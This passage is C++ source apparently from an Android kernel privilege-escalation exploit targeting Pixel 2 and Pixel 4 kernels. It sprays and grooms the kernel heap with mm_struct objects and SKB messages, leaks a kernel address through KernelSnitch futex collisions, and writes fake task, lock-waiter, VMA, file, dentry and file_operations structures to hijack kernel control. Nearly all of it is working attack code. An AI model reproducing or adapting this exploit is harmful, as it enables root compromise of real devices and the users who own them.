        for (size_t off = 0; off < bytes; off += kPmd) {
            base[off] = 1;
        }
        (void) madvise(p, bytes, MADV_DONTNEED);
        g_heap.capture_map = p;
        g_heap.capture_map_len = bytes;
        return true;
    }

    bool capture_payload_in_user_pages(const unsigned char *payload, size_t bytes) {
        constexpr size_t kPage = 4096;
        if ((!g_heap.capture_map || g_heap.capture_map_len < bytes) &&
            !prepare_capture_pages(bytes)) return false;
        auto *base = static_cast<volatile unsigned char *>(g_heap.capture_map);
        for (size_t off = 0; off < bytes; off += kPage) {
            base[off] = payload[0];
            memcpy(const_cast<unsigned char *>(base + off), payload, kPage);
        }
        __asm__ volatile("" ::: "memory");
        return true;
    }

    void create_reclaim_pool() {
        g_heap.reclaim_senders.clear();
        for (size_t i = 0; i < kReclaimSocketPairs; i++) {
            const int32_t s = make_pool_socketpair();
            if (s >= 0) g_heap.reclaim_senders.push_back(s);
        }
    }

    void exit_thread_handler(int) {
        syscall(SYS_exit, 0);
        __builtin_unreachable();
    }

    /* Install the raw per-thread exit handler and unblock SIGUSR2 in the
     * calling thread.  Any pthreads created afterwards inherit the unblocked
     * mask; installing or unblocking only after they exist leaves them sleeping
     * through tgkill() and defeats terminate_extra_threads(). */
    void install_exit_thread_handler() {
        struct sigaction sa {};
        sa.sa_handler = exit_thread_handler;
        sigemptyset(&sa.sa_mask);
        sa.sa_flags = 0;
        (void) sigaction(SIGUSR2, &sa, nullptr);
        sigset_t set;
        sigemptyset(&set);
        sigaddset(&set, SIGUSR2);
        (void) pthread_sigmask(SIG_UNBLOCK, &set, nullptr);
    }

    /* KernelSnitch collision discovery creates ~1024 detached pthreads that
     * remain asleep on futexes after context_destroy().  The parked leak child
     * must not retain them, or every run leaks a thousand kernel stacks.  Send
     * each sibling a signal whose handler performs the raw per-thread exit
     * syscall, then wait for /proc/self/task to shrink to the caller. */
    void terminate_extra_threads() {
        install_exit_thread_handler();
        /* Use the raw syscall: clone_leak_child uses raw clone(SIGCHLD), so
         * bionic's cached getpid() still holds the parent's PID in this child. */
        const pid_t pid = static_cast<pid_t>(syscall(SYS_getpid));
        const long self = static_cast<long>(syscall(SYS_gettid));
        int last_remaining = 0;
        for (int round = 0; round < 500; round++) {
            DIR *dir = opendir("/proc/self/task");
            if (!dir) break;
            int remaining = 0;
            struct dirent *ent = nullptr;
            while ((ent = readdir(dir)) != nullptr) {
                char *end = nullptr;
                const long tid = strtol(ent->d_name, &end, 10);
                if (end == ent->d_name || tid <= 0 || tid == self) continue;
                remaining++;
                (void) syscall(SYS_tgkill, pid, static_cast<int32_t>(tid), SIGUSR2);
            }
            closedir(dir);
            last_remaining = remaining;
            if (remaining == 0) break;
            usleep(10000);
        }
        if (last_remaining != 0) {
            pr_warning("[select-spray] terminate_extra_threads remaining=%d\n",
                       last_remaining);
        }
    }

    /* The parked leak child has an intentionally corrupted mm->mmap and must
     * never exit, but it should not hold the caller's stdio/session pipes open.
     * Keep only the sockets that pin the fake payload page, close everything
     * else, then park with no stdio. */
    void close_parked_leak_child_fds() {
        struct rlimit rl {};
        rlim_t max_fd = 4096;
        if (getrlimit(RLIMIT_NOFILE, &rl) == 0 && rl.rlim_max != RLIM_INFINITY)
            max_fd = rl.rlim_max;
        if (max_fd > 65536) max_fd = 65536;
        std::vector<unsigned char> keep(static_cast<size_t>(max_fd) + 1, 0);
        auto mark = [&](int32_t fd) {
            if (fd >= 0 && static_cast<rlim_t>(fd) < max_fd)
                keep[static_cast<size_t>(fd)] = 1;
        };
        mark(g_heap.reclaim_fd[0]);
        mark(g_heap.reclaim_fd[1]);
        for (size_t i = 0; i < g_ctl_sender_count; i++) {
            mark(g_ctl_senders[i].send_fd);
            mark(g_ctl_senders[i].recv_fd);
        }
        for (int32_t fd : g_heap.pool_fds) mark(fd);
        for (int32_t fd : g_heap.reclaim_senders) mark(fd);
        for (rlim_t fd = 0; fd < max_fd; fd++) {
            if (!keep[static_cast<size_t>(fd)]) close(static_cast<int32_t>(fd));
        }
    }

    void fill_lock_waiter(unsigned char *skb, size_t lock_off, size_t w0_off,
                          uintptr_t payload_base) {
        const uintptr_t lock = payload_base + lock_off;
        const uintptr_t w0 = payload_base + w0_off;
        put32(skb, lock_off + 0x00, 0);
        put64(skb, lock_off + 0x08, w0);
        put64(skb, lock_off + 0x10, w0);
        put64(skb, lock_off + 0x18, 0);
        put64(skb, w0_off + 0x00, 1);
        put64(skb, w0_off + 0x08, 0);
        put64(skb, w0_off + 0x10, 0);
        put64(skb, w0_off + 0x18, w0 + 0x18);
        put64(skb, w0_off + 0x20, 0);
        put64(skb, w0_off + 0x28, 0);
        put64(skb, w0_off + 0x30, 0);
        put64(skb, w0_off + 0x38, lock);
        put32(skb, w0_off + 0x40, static_cast<uint32_t>(FAKE_LOCK_TOP_WAITER_PRIO));
        put64(skb, w0_off + 0x48, 0);
    }

    void fill_fake_task(unsigned char *skb, size_t task_off,
                        const kernel::TargetAbiGeometry &abi) {
        const kernel::FakeTaskGeometry &ft = abi.fake_task;
        put32(skb, task_off + static_cast<size_t>(ft.usage_off), 0x100);
        put32(skb, task_off + static_cast<size_t>(ft.prio_off),
              static_cast<uint32_t>(FAKE_TASK_PRIO));
        put32(skb, task_off + static_cast<size_t>(ft.normal_prio_off),
              static_cast<uint32_t>(FAKE_TASK_PRIO));
        put32(skb, task_off + static_cast<size_t>(ft.pi_lock_off), 0);
        put64(skb, task_off + static_cast<size_t>(ft.pi_waiters_off), 0);
        put64(skb, task_off + static_cast<size_t>(ft.pi_waiters_off) + 8, 0);
        put64(skb, task_off + static_cast<size_t>(ft.task_group_off),
              profile::slide_root_task_group());
        if (ft.pi_top_task_off != 0) {
            put64(skb, task_off + static_cast<size_t>(ft.pi_top_task_off),
                  profile::slide_init_task());
        }
        put64(skb, task_off + static_cast<size_t>(ft.pi_blocked_on_off), 0);
    }

    void fill_fake_path(unsigned char *skb, uintptr_t payload_base,
                        const PayloadLayout &pl,
                        uintptr_t fake_file, uintptr_t fake_inode,
                        size_t dentry_off, size_t file_off, size_t inode_off,
                        uint64_t magic_start, uintptr_t vm_next,
                        uint64_t mm_binfmt_off) {
        const uintptr_t fake_mount = payload_base + pl.mount;
        const uintptr_t fake_vfsmount = fake_mount + 0x20;
        const uintptr_t fake_root = payload_base + pl.root_dentry;
        const uintptr_t fake_dentry = payload_base + dentry_off;
        const uintptr_t fake_vma = payload_base + (magic_start == kMapMagic1
                ? pl.vma1 : pl.vma2);

        /* Fake VMA: vm_file + valid addresses only; the initial PI write's
         * parent-side relink clobbers vm_end with mm_addr, which is harmless. */
        put64(skb, (size_t)(fake_vma - payload_base) + 0x00, magic_start);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x08, 0x2222333344445555ULL);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x10, vm_next);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x18, 0);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x40, g_leak_owner_mm);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x50, 0x5); /* r-xp */
        put64(skb, (size_t)(fake_vma - payload_base) + 0x90, 0);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x98, 0);
        put64(skb, (size_t)(fake_vma - payload_base) + 0xa0, fake_file);
        put64(skb, (size_t)(fake_vma - payload_base) + 0xa8, 0);

        /* Fake file: f_path and f_inode. */
        put64(skb, file_off + 0x10, fake_vfsmount);
        put64(skb, file_off + 0x18, fake_dentry);
        put64(skb, file_off + 0x20, fake_inode);
        put64(skb, file_off + 0x28, 0);
        put64(skb, file_off + 0x38, 0x1000);

        /* Fake inode: only i_sb/i_ino are read by show_map_vma. */
        const uint64_t binfmt_addr =
                static_cast<uint64_t>(g_leak_owner_mm) + mm_binfmt_off;
        const uint64_t word_addr = binfmt_addr + (magic_start == kMapMagic1 ? 0 : 4);
        put64(skb, inode_off + 0x28, word_addr - 0x10);
        put64(skb, inode_off + 0x40, 0);

        /* Fake dentry A + its root parent B; static path string "x". */
        put64(skb, dentry_off + 0x10, 1); /* d_hash.pprev nonzero: hashed */
        put64(skb, dentry_off + 0x18, fake_root);
        put32(skb, dentry_off + 0x20, 0);
        put32(skb, dentry_off + 0x24, 1);
        put64(skb, dentry_off + 0x28, payload_base + pl.static_name);
        put64(skb, dentry_off + 0x30, 0);
        put64(skb, dentry_off + 0x60, 0);
        put64(skb, dentry_off + 0x68, 0);

        /* Shared fake mount + root dentry. */
        put64(skb, pl.mount + 0x10, fake_mount);
        put64(skb, pl.mount + 0x18, 0);
        put64(skb, pl.mount + 0x20, fake_root);
        put64(skb, pl.mount + 0x28, 0);
        put64(skb, pl.mount + 0x30, 0);
        put64(skb, pl.mount + 0xe8, 0);
        put64(skb, pl.root_dentry + 0x10, 1);
        put64(skb, pl.root_dentry + 0x18, fake_root);
        put64(skb, pl.root_dentry + 0x60, 0);
        skb[pl.static_name] = 'x';
        skb[pl.static_name + 1] = 0;
    }

    bool build_payload(unsigned char *skb, uintptr_t payload_base,
                       const profile::SigreturnLayout &layout,
                       uintptr_t image_base, PageMode mode,
                       uintptr_t fixed_value, bool value_from_fops,
                       uintptr_t *value_out,
                       const kernel::TargetAbiGeometry &abi) {
        const PayloadLayout &pl = abi.is_linux_4_4 ? kPixel2Payload : kPixel4Payload;
        memset(skb, 0, SKB_SEND_SIZE);
        fill_fake_task(skb, pl.fake_task, abi);

        if (mode == PageMode::Leak) {
            g_heap.payload_base = payload_base;
            for (size_t i = 0; i < pl.pair_count; i++) {
                const size_t poff = pl.pair_base + i * kPairStride;
                fill_lock_waiter(skb, poff, poff + 0x40, payload_base);
            }
            const uintptr_t vma1 = payload_base + pl.vma1;
            const uintptr_t vma2 = payload_base + pl.vma2;
            const uintptr_t file1 = payload_base + pl.file1;
            const uintptr_t file2 = payload_base + pl.file2;
            const uintptr_t inode1 = payload_base + pl.inode1;
            const uintptr_t inode2 = payload_base + pl.inode2;
            fill_fake_path(skb, payload_base, pl, file1, inode1,
                           pl.dentry1, pl.file1, pl.inode1,
                           kMapMagic1, vma2, abi.mm_binfmt_off);
            fill_fake_path(skb, payload_base, pl, file2, inode2,
                           pl.dentry2, pl.file2, pl.inode2,
                           kMapMagic2, 0, abi.mm_binfmt_off);
            g_heap.fake_vma = vma1;
            g_heap.fake_inode = inode1;
            g_heap.pair_base = payload_base + pl.pair_base;
            g_heap.next_pair = 1; /* pair 0 is used for the initial mmap write */
            g_heap.fake_lock = payload_base + pl.pair_base;
            g_heap.fake_w0 = g_heap.fake_lock + 0x40;
            g_heap.fake_task = payload_base + pl.fake_task;
            *value_out = vma1;
            return true;
        }

        fill_lock_waiter(skb, pl.lock, pl.w0, payload_base);
        const uintptr_t fake_lock = payload_base + pl.lock;
        const uintptr_t fake_w0 = payload_base + pl.w0;
        const uintptr_t fake_task = payload_base + pl.fake_task;
        const uintptr_t fake_fops = payload_base + pl.fops;
        const uintptr_t value = value_from_fops ? fake_fops : fixed_value;

        if (value_from_fops) {
            if (!image_base || !layout.configfs_read_off || !layout.configfs_write_off ||
                !layout.ashmem_ioctl_off || !layout.ashmem_compat_ioctl_off ||
                !layout.ashmem_mmap_off || !layout.ashmem_open_off ||
                !layout.ashmem_release_off || !layout.noop_llseek_off) {
                return false;
            }
            auto text = [image_base](uint64_t off) -> uint64_t {
                return static_cast<uint64_t>(image_base) + off;
            };
            const kernel::FileOpsGeometry &fo = abi.fops;
            put64(skb, pl.fops + 0x00, 0);
            put64(skb, pl.fops + 0x08, text(*layout.noop_llseek_off));
            put64(skb, pl.fops + 0x10, text(*layout.configfs_read_off));
            put64(skb, pl.fops + 0x18, text(*layout.configfs_write_off));
            put64(skb, pl.fops + fo.ioctl_off, text(*layout.ashmem_ioctl_off));
            put64(skb, pl.fops + fo.compat_ioctl_off, text(*layout.ashmem_compat_ioctl_off));
            put64(skb, pl.fops + fo.mmap_off, text(*layout.ashmem_mmap_off));
            put64(skb, pl.fops + fo.open_off, text(*layout.ashmem_open_off));
            put64(skb, pl.fops + fo.release_off, text(*layout.ashmem_release_off));
        }

        g_heap.payload_base = payload_base;
        g_heap.fake_lock = fake_lock;
        g_heap.fake_w0 = fake_w0;
        g_heap.fake_task = fake_task;
        g_heap.fake_fops = fake_fops;
        g_heap.fake_inode = 0;
        g_heap.fake_vma = 0;
        g_heap.pair_base = 0;
        g_heap.next_pair = 0;
        *value_out = value;
        return true;
    }

    uintptr_t prepare_kernel_page(PageMode mode, uintptr_t fixed_value,
                                  bool value_from_fops, bool include_fops,
                                  uintptr_t image_base, uintptr_t scan_hint,
                                  uintptr_t *value_out, uintptr_t *mm_out) {
        cleanup_heap_state(true);
        {
            struct rlimit rl {};
            int nice_value = -20;
            if (getrlimit(RLIMIT_NICE, &rl) == 0 && rl.rlim_cur != RLIM_INFINITY) {
                const long allowed = 20L - static_cast<long>(rl.rlim_cur);
                nice_value = static_cast<int>(allowed < -20 ? -20 : allowed);
            }
            errno = 0;
            if (setpriority(PRIO_PROCESS, 0, nice_value) != 0) {
                pr_warning("[select-spray] setpriority(%d) failed errno=%d\n",
                           nice_value, errno);
            }
        }

        struct timespec t_spray {};
        clock_gettime(CLOCK_MONOTONIC, &t_spray);
        auto elapsed_ms = [&t_spray]() -> long long {
            struct timespec now {};
            clock_gettime(CLOCK_MONOTONIC, &now);
            return static_cast<long long>(now.tv_sec - t_spray.tv_sec) * 1000LL +
                   static_cast<long long>(now.tv_nsec - t_spray.tv_nsec) / 1000000LL;
        };

        const auto &abi = current_abi();
        const size_t reclaim_message_bytes = abi.reclaim_message_bytes;
        const size_t reclaim_msgs_target = kReclaimMsgsTarget;
        const bool user_page_capture = abi.is_linux_4_4;
        const size_t capture_bytes = (mode == PageMode::Leak)
                ? kPixel2KASLRPostBytes : kPixel2PostCaptureBytes;
        const size_t post_prefill =
                user_page_capture ? 0 : kReclaimPrefillMsgsTarget;
        const size_t mm_objs_per_slab = kOrder3Size / abi.mm_struct_stride;
        const size_t prepare_count = (user_page_capture ? 16 : 8) * mm_objs_per_slab;
        const size_t spray_count = kSpraySlabs * mm_objs_per_slab;
        const size_t pre_count = user_page_capture
                ? 2 * mm_objs_per_slab
                : mm_objs_per_slab - 1;
        const size_t post_count = mm_objs_per_slab;
        g_heap.prepare_children.assign(prepare_count, 0);
        g_heap.prepare_memfds.assign(prepare_count, -1);
        g_heap.spray_children.assign(spray_count, 0);
        g_heap.spray_memfds.assign(spray_count, -1);
        g_heap.pre_children.assign(pre_count, 0);
        g_heap.pre_memfds.assign(pre_count, -1);
        g_heap.post_children.assign(post_count, 0);
        g_heap.post_memfds.assign(post_count, -1);

        auto skb_buffer = std::make_unique<unsigned char[]>(SKB_SEND_SIZE);
        memset(skb_buffer.get(), 0x41, SKB_SEND_SIZE);

        pr_info("[select-spray] preparing heap: %zu prepare + %zu spray mm objects +%lldms\n",
                prepare_count, spray_count, elapsed_ms());
        (void) seed_normal_high_order_pages();
        pr_info("[select-spray] heap seed done +%lldms\n", elapsed_ms());
        allocate_pinned_memfds(prepare_count, g_heap.prepare_memfds, "prepare");
        allocate_pinned_memfds(spray_count, g_heap.spray_memfds, "spray");
        pr_info("[select-spray] initializing kernelsnitch +%lldms\n", elapsed_ms());

        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));
        if (cpu_count <= 0) cpu_count = 1;
        auto *ks = lsprivilege::kernelsnitch::context_init(
                abi.mm_struct_stride, MM_ORDER, static_cast<size_t>(cpu_count),
                KERNELSNITCH_COLLISIONS, 0, static_cast<size_t>(main_cpu()));
        if (!ks) {
            cleanup_heap_state(true);
            return 0;
        }
        g_ks_for_child = ks;
        pr_info("[select-spray] mm spray + kernelsnitch ready (cpu=%d table=%zu collisions=%zu) +%lldms\n",
                cpu_count, ks->futex_hash_table_size, ks->collisions, elapsed_ms());


        int32_t start_gate[2] = {-1, -1};
        int32_t exit_gate[2] = {-1, -1};
        if (pipe(start_gate) != 0 || pipe(exit_gate) != 0) {
            if (start_gate[0] >= 0) close(start_gate[0]);
            if (start_gate[1] >= 0) close(start_gate[1]);
            if (exit_gate[0] >= 0) close(exit_gate[0]);
            if (exit_gate[1] >= 0) close(exit_gate[1]);
            cleanup_heap_state(true);
            lsprivilege::kernelsnitch::context_destroy(ks);
            g_ks_for_child = nullptr;
            return 0;
        }
        g_leak_start_read = start_gate[0];
        g_leak_start_write = start_gate[1];
        g_leak_gate_read = exit_gate[0];
        g_leak_gate_write = exit_gate[1];
        /* Fill the target slab with a single uninterrupted allocation burst.
         * one slab minus one pre children, the leak child, and one slab of post
         * children cover any partial-slab offset and slab boundary around the
         * leak child.  Opening memfds / reaping starts only after all objects
         * are allocated, so background allocations cannot land in the target
         * slab.
         *
         * Between every child fork, queue one persistent order-3 SKB message.
         * The message allocates both a kmalloc-4k linear head and an order-3
         * data frag, so any free order-3 buddy released while the mm_struct
         * cache grows is immediately consumed and pinned by this queued SKB
         * (or by a pinned task/sighand/signal slab).  Without this, the target
         * slab's order-3 buddy can be freed later during the long collision
         * wait, letting the target slab coalesce into a higher buddy order so
         * the post-free order-3 reclaim burst misses it. */
        int32_t pin_pair[2] = {-1, -1};
        int32_t pin_sender = -1;
        auto pin_order3_buddy = [&]() {
            if (!user_page_capture || pin_sender < 0) return;
            struct iovec pin_iov {};
            pin_iov.iov_base = skb_buffer.get();
            pin_iov.iov_len = reclaim_message_bytes;
            struct msghdr pin_msg {};
            pin_msg.msg_iov = &pin_iov;
            pin_msg.msg_iovlen = 1;
            const ssize_t sent = sendmsg(pin_sender, &pin_msg, MSG_DONTWAIT);
            if (sent != static_cast<ssize_t>(reclaim_message_bytes)) {
                pr_warning("[select-spray] order3 pin send ret=%zd errno=%d\n",
                           sent, errno);
            }
        };
        if (user_page_capture) {
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, pin_pair) != 0) {
                pin_pair[0] = pin_pair[1] = -1;
            } else {
                int32_t sndbuf = 4 << 20;
                (void) setsockopt(pin_pair[0], SOL_SOCKET, SO_SNDBUF,
                                  &sndbuf, sizeof(sndbuf));
                for (int32_t i = 0; i < 2; i++) {
                    const int32_t fl = fcntl(pin_pair[i], F_GETFL, 0);
                    if (fl >= 0) (void) fcntl(pin_pair[i], F_SETFL, fl | O_NONBLOCK);
                    g_heap.pool_fds.push_back(pin_pair[i]);
                }
            }
            pin_sender = pin_pair[0];
            pin_order3_buddy();
        }
        constexpr size_t kPixel4BurstBatch = 8;
        if (user_page_capture) {
            for (size_t i = 0; i < g_heap.pre_children.size(); i++) {
                g_heap.pre_children[i] = clone_worker_child();
                pin_order3_buddy();
            }
        } else {
            /* Pixel 4 stays below Android's 32-process phantom limit: create
             * at most 8 live children per batch, pin each mm_struct with its
             * /proc/<pid>/mem memfd, then kill/reap all but the retained
             * zombies before the next batch. */
            kernel::pin_to_core(static_cast<size_t>(main_cpu()));
            for (size_t base = 0; base < g_heap.pre_children.size();
                 base += kPixel4BurstBatch) {
                const size_t end = std::min(base + kPixel4BurstBatch,
                                            g_heap.pre_children.size());
                for (size_t i = base; i < end; i++) {
                    g_heap.pre_children[i] = clone_worker_child();
                }
                for (size_t i = base; i < end; i++) {
                    g_heap.pre_memfds[i] = open_proc_mem(g_heap.pre_children[i]);
                    (void) kill(g_heap.pre_children[i], SIGKILL);
                    if ((i % 4) == 0) {
                        wait_for_zombie_noreap_spin(g_heap.pre_children[i]);
                    } else {
                        kill_and_reap_spin(g_heap.pre_children[i]);
                        g_heap.pre_children[i] = 0;
                    }
                }
            }
        }
        if (user_page_capture) {
            kernel::pin_to_core(static_cast<size_t>(main_cpu()));
            create_reclaim_pool();
        }
        struct iovec pre_iov {};
        pre_iov.iov_base = skb_buffer.get();
        pre_iov.iov_len = reclaim_message_bytes;
        struct msghdr pre_msg {};
        pre_msg.msg_iov = &pre_iov;
        pre_msg.msg_iovlen = 1;
        auto drain_unmovable_order3 = [&](size_t count) {
            if (!user_page_capture) return;
            size_t sent_total = 0;
            std::vector<unsigned char> active(g_heap.reclaim_senders.size(), 1);
            bool progress = true;
            while (sent_total < count && progress) {
                progress = false;
                for (size_t i = 0; i < g_heap.reclaim_senders.size() &&
                                   sent_total < count; i++) {
                    if (!active[i]) continue;
                    const ssize_t sent = sendmsg(g_heap.reclaim_senders[i],
                                                 &pre_msg, MSG_DONTWAIT);
                    if (sent == static_cast<ssize_t>(reclaim_message_bytes)) {
                        sent_total++;
                        progress = true;
                    } else {
                        active[i] = 0;
                    }
                }
            }
            if (count) {
                pr_info("[select-spray] order3 buddy drain=%zu/%zu\n",
                        sent_total, count);
            }
        };
        if (user_page_capture) drain_unmovable_order3(512);
        const pid_t leak_child = clone_leak_child();
        if (user_page_capture) {
            drain_unmovable_order3(512);
            pin_order3_buddy();
        }
        if (user_page_capture) {
            for (size_t i = 0; i < g_heap.post_children.size(); i++) {
                g_heap.post_children[i] = clone_worker_child();
                pin_order3_buddy();
            }
        } else {
            for (size_t base = 0; base < g_heap.post_children.size();
                 base += kPixel4BurstBatch) {
                const size_t end = std::min(base + kPixel4BurstBatch,
                                            g_heap.post_children.size());
                for (size_t i = base; i < end; i++) {
                    g_heap.post_children[i] = clone_worker_child();
                }
                for (size_t i = base; i < end; i++) {
                    g_heap.post_memfds[i] = open_proc_mem(g_heap.post_children[i]);
                    (void) kill(g_heap.post_children[i], SIGKILL);
                    const size_t burst_index = g_heap.pre_children.size() + 1 + i;
                    if ((burst_index % 4) == 0) {
                        wait_for_zombie_noreap_spin(g_heap.post_children[i]);
                    } else {
                        kill_and_reap_spin(g_heap.post_children[i]);
                        g_heap.post_children[i] = 0;
                    }
                }
            }
        }
        g_leak_start_read = -1;
        g_leak_start_write = -1;
        g_leak_gate_read = -1;
        g_leak_gate_write = -1;
        close(start_gate[0]);
        close(exit_gate[0]);
        g_heap.leak_child_pid = leak_child;
        g_heap.leak_exit_fd = exit_gate[1];
        auto open_leak_memfd = [&]() {
            g_heap.leak_memfd = open_proc_mem(leak_child);
            char linkpath[64], target[128] = {0};
            snprintf(linkpath, sizeof(linkpath), "/proc/self/fd/%d", g_heap.leak_memfd);
            const ssize_t rl = readlink(linkpath, target, sizeof(target) - 1);
            pr_info("[select-spray] leak_memfd=%d pid=%d link=%s\n",
                    g_heap.leak_memfd, leak_child,
                    rl > 0 ? target : "(none)");
        };
        if (user_page_capture) {
            for (size_t i = 0; i < g_heap.pre_children.size(); i++) {
                g_heap.pre_memfds[i] = open_proc_mem(g_heap.pre_children[i]);
                (void) kill(g_heap.pre_children[i], SIGKILL);
            }
            open_leak_memfd();
            for (size_t i = 0; i < g_heap.post_children.size(); i++) {
                g_heap.post_memfds[i] = open_proc_mem(g_heap.post_children[i]);
                (void) kill(g_heap.post_children[i], SIGKILL);
            }
            /* Keep at least one zombie in every four consecutive child slots.
             * Each task_struct slab holds 8 objects and sighand/signal hold
             * 15/32, so every slab allocated during the burst retains a zombie.
             * Their order-3 slab pages keep the target mm_struct slab's
             * order-3 buddy allocated until the reclaim SKBs have captured the
             * target page, while staying under Android's 32 phantom-process
             * limit. */
            for (size_t i = 0; i < g_heap.pre_children.size(); i++) {
                if ((i % 4) == 0) {
                    wait_for_zombie_noreap(g_heap.pre_children[i]);
                } else {
                    kill_and_reap(g_heap.pre_children[i]);
                    g_heap.pre_children[i] = 0;
                }
            }
            for (size_t i = 0; i < g_heap.post_children.size(); i++) {
                const size_t burst_index = g_heap.pre_children.size() + 1 + i;
                if ((burst_index % 4) == 0) {
                    wait_for_zombie_noreap(g_heap.post_children[i]);
                } else {
                    kill_and_reap(g_heap.post_children[i]);
                    g_heap.post_children[i] = 0;
                }
            }
        } else {
            open_leak_memfd();
        }
        {
            const char release = 1;
            (void) write(start_gate[1], &release, 1);
            close(start_gate[1]);
            if (user_page_capture) {
                /* Keep exit_gate[1] open: the leak child stays alive while we
                 * scan and prefill so its mm_struct slab stays pinned. */
            } else {
                /* Pixel 4 exits the leak child before collision scanning, as
                 * the original 4.14 release sequence expects. */
                (void) write(exit_gate[1], &release, 1);
                close(exit_gate[1]);
                g_heap.leak_exit_fd = -1;
            }
        }


        pr_info("[select-spray] finding futex collisions... +%lldms\n", elapsed_ms());
        long long last_beat = 0;
        constexpr uint64_t kCollisionTimeoutMs = 120000;
        bool collision_done = false;
        for (;;) {
            if (!user_page_capture) {
                int32_t status = 0;
                const pid_t wp = waitpid(leak_child, &status, WNOHANG);
                if (wp == leak_child) {
                    g_heap.leak_child_pid = -1;
                    collision_done = true;
                    break;
                }
                if (wp < 0 && errno != EINTR) {
                    pr_warning("waitpid leak child errno=%d\n", errno);
                    break;
                }
            } else {
                if (ks->state == lsprivilege::kernelsnitch::KERNELSNITCH_COLLISIONS_FOUND ||
                    ks->state == lsprivilege::kernelsnitch::KERNELSNITCH_COLLISIONS_NOT_FOUND) {
                    if (ks->state == lsprivilege::kernelsnitch::KERNELSNITCH_COLLISIONS_NOT_FOUND ||
                        __atomic_load_n(&ks->child_ready, __ATOMIC_ACQUIRE)) {
                        collision_done = true;
                        break;
                    }
                }
                int32_t status = 0;
                const pid_t wp = waitpid(leak_child, &status, WNOHANG);
                if (wp == leak_child) {
                    pr_warning("leak child exited early status=%d\n", status);
                    g_heap.leak_child_pid = -1;
                    break;
                }
                if (wp < 0 && errno != EINTR) {
                    pr_warning("waitpid leak child errno=%d\n", errno);
                    break;
                }
            }
            const long long waited = elapsed_ms();
            if (static_cast<uint64_t>(waited) >= kCollisionTimeoutMs) {
                pr_warning("leak child stuck >%llums, killing it\n",
                           static_cast<unsigned long long>(kCollisionTimeoutMs));
                if (!user_page_capture && g_heap.leak_child_pid > 0) {
                    kill_and_reap(g_heap.leak_child_pid);
                    g_heap.leak_child_pid = -1;
                }
                break;
            }
            if (waited - last_beat >= 2000) {
                last_beat = waited;
                pr_info("[select-spray]   collisions %llds\n", waited / 1000);
            }
            usleep(10000);
        }
        if (!collision_done ||
            !lsprivilege::kernelsnitch::context_has_collisions(ks)) {
            pr_warning("[select-spray] futex collisions not found\n");
            lsprivilege::kernelsnitch::context_destroy(ks);
            g_ks_for_child = nullptr;
            cleanup_heap_state(true);
            return 0;
        }
        pr_info("[select-spray] futex collisions found +%lldms\n", elapsed_ms());

        if (scan_hint) {
            const uintptr_t span = 8ULL << 30;
            uintptr_t lo = scan_hint > span ? scan_hint - span : P0_PAGE_OFFSET;
            if (lo < P0_PAGE_OFFSET) lo = P0_PAGE_OFFSET;
            uintptr_t hi = scan_hint + span;
            if (hi < scan_hint) hi = DIRECT_MAP_END;
            lsprivilege::kernelsnitch::context_set_scan_range(ks, lo, hi);
            pr_info("[select-spray] narrowed scan 0x%zx-0x%zx\n", lo, hi);
        }

        const int32_t scan_rc = lsprivilege::kernelsnitch::context_scan(ks);
        const uintptr_t leaked_raw = lsprivilege::kernelsnitch::context_result(ks);
        pr_info("[select-spray] mm_struct leak rc=%d value=0x%zx +%lldms\n",
                scan_rc, leaked_raw, elapsed_ms());
        lsprivilege::kernelsnitch::context_destroy(ks);
        g_ks_for_child = nullptr;
        kernel::pin_to_core(static_cast<size_t>(main_cpu()));

        uintptr_t leaked = leaked_raw | (static_cast<uintptr_t>(0xf) << 56);
        if (leaked == static_cast<uintptr_t>(-1) ||
            leaked < KERNELSNITCH_IDENTITY_START || leaked >= DIRECT_MAP_END) {
            pr_warning("[select-spray] mm_struct leak failed value=0x%zx\n", leaked_raw);
            cleanup_heap_state(true);
            return 0;
        }
        g_heap.mm_addr = leaked;
        if (mm_out) *mm_out = leaked;

        const uintptr_t base = leaked & ~(kOrder3Size - 1);
        const bool use_ctl_page = abi.is_linux_4_4;
        const uintptr_t payload_base = use_ctl_page
                ? base : base - static_cast<uintptr_t>(abi.skb_data_delta);
        if (!build_payload(skb_buffer.get(), payload_base,
                           session::g_exploit_session.profile.sigreturn_layout(),
                           image_base, mode, fixed_value, value_from_fops,
                           value_out, abi)) {
            pr_warning("[select-spray] payload build rejected\n");
            cleanup_heap_state(true);
            return 0;
        }

        if (use_ctl_page) {
            /* The first 16 payload bytes are unused by the compact fake
             * objects, so they double as a valid non-SOL_SOCKET cmsghdr for
             * the control-buffer allocation path. */
            put64(skb_buffer.get(), 0, kPixel2CtlCmsgLen);
            put32(skb_buffer.get(), 8, 0xdead);
            put32(skb_buffer.get(), 12, 0);
            if (!arm_ctl_page_sender(skb_buffer.get(), kPixel2CtlBytes)) {
                pr_warning("[select-spray] ctl sender arm failed errno=%d\n",
                           errno);
                cleanup_heap_state(true);
                return 0;
            }
        }

        int32_t raw_sv[2] = {-1, -1};
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, raw_sv) != 0) {
            pr_warning("[select-spray] socketpair errno=%d\n", errno);
            cleanup_heap_state(true);
            return 0;
        }
        const int32_t hi0 = static_cast<int32_t>(fcntl(raw_sv[0], F_DUPFD_CLOEXEC, 512));
        const int32_t hi1 = static_cast<int32_t>(fcntl(raw_sv[1], F_DUPFD_CLOEXEC, 512));
        close(raw_sv[0]);
        close(raw_sv[1]);
        if (hi0 < 0 || hi1 < 0) {
            if (hi0 >= 0) close(hi0);
            if (hi1 >= 0) close(hi1);
            cleanup_heap_state(true);
            return 0;
        }
        g_heap.reclaim_fd[0] = hi0;
        g_heap.reclaim_fd[1] = hi1;
        g_heap.active = true;

        int32_t sndbuf = 4 << 20;
        setsockopt(g_heap.reclaim_fd[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        const int32_t fl = fcntl(g_heap.reclaim_fd[0], F_GETFL, 0);
        if (fl >= 0) fcntl(g_heap.reclaim_fd[0], F_SETFL, fl | O_NONBLOCK);

        int32_t shaping[2] = {-1, -1};
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, shaping) != 0) {
            cleanup_heap_state(true);
            return 0;
